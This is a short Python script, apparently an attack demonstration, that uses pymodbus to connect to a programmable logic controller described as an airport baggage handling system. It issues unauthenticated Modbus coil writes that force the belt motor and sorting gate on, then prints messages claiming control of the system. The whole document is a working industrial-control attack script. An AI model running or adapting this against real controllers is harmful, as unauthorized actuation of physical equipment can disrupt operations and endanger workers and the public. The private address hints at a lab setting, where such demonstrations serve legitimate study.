from pymodbus.client import ModbusTcpClient
import time

PLC_IP = "172.20.20.10"
c = ModbusTcpClient(PLC_IP, port=502)
c.connect()
print("[ATTACK] Connecting to Baggage Handling System at", PLC_IP)
print("[ATTACK] Forcing Belt Motor ON without authorization...")
c.write_coil(address=0, value=True)
c.write_coil(address=1, value=True)
time.sleep(1)
coils = c.read_coils(address=0, count=8)
print("[RESULT] Belt Motor   :", "ON" if coils.bits[0] else "OFF")
print("[RESULT] Sorting Gate :", "ON" if coils.bits[1] else "OFF")
print("[ATTACK] Attacker now controls the baggage system!")
c.close()
